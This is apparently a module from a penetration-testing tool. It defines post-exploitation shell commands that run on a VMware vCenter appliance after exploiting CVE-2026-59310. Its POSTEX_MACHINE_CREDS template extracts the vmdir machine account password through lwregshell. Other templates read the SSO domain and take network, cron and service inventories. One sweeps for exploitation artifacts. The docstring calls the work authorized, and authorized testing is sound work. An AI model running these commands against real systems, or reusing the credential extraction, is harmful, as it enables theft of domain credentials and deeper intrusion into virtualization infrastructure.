"""Post-assessment command templates executed through authorized CVE-2026-59310 validation and VAMI output retrieval.

The evidence and credential collection patterns are informed by public QUIRSO incident-response reporting.
ESXi destruction, ransomware, and stealth persistence remain outside project scope.
"""

POSTEX_SYSINFO = ("id; uname -a; cat /etc/vmware-release 2>/dev/null; "
                  "cat /etc/applmgmt/appliance/version 2>/dev/null; "
                  "ls -la /etc/cron.d/ | head -30")

POSTEX_MACHINE_CREDS = (
    "/opt/likewise/bin/lwregshell list_values "
    "'[HKEY_THIS_MACHINE\\services\\vmdir]' 2>/dev/null | "
    "grep -E 'dcAccountDN|dcAccountPassword'"
)

POSTEX_SSO_DOMAIN = (
    "/opt/likewise/bin/lwregshell list_values "
    "'[HKEY_THIS_MACHINE\\services\\vmdir]' 2>/dev/null | grep dcAccountDN | "
    "grep -oE 'dc=.*' | sed 's/^dc=//;s/,dc=/./g;s/\"//g'"
)

# Environment evidence: network, services, forwarding, scheduled tasks, and SSO state
POSTEX_RECON_NET = ("ip addr 2>/dev/null | grep -E 'inet |^[0-9]+:'; "
                    "ss -tlnp 2>/dev/null | head -40; cat /etc/resolv.conf")
POSTEX_RECON_CRON = ("ls -la /etc/cron.d/ /var/spool/cron/ 2>/dev/null; "
                     "grep -rl syslog.log /etc/cron.d/ 2>/dev/null")
POSTEX_VMWARE_STATE = ("service-control --status 2>/dev/null | head -30; "
                       "ls /usr/lib/vmware-vmafd/ 2>/dev/null | head")
POSTEX_IOC_SWEEP = ("find / -name '*-syslog.log' "
                    "-not -path '/var/log/vmware/*' -not -path '/storage/log/vmware/*' "
                    "2>/dev/null | head -20; "
                    "ls -la /opt/vmware/share/htdocs/ 2>/dev/null")

POSTEX_ACTIONS = {
    "sysinfo": ("System information / version check", POSTEX_SYSINFO),
    "machine-creds": ("Collect vmdir machine account", POSTEX_MACHINE_CREDS),
    "sso-domain": ("Read SSO domain", POSTEX_SSO_DOMAIN),
    "net": ("Network and listening ports", POSTEX_RECON_NET),
    "cron": ("Scheduled-task inventory", POSTEX_RECON_CRON),
    "vmware": ("VMware service status", POSTEX_VMWARE_STATE),
    "ioc": ("59310 artifact sweep", POSTEX_IOC_SWEEP),
}
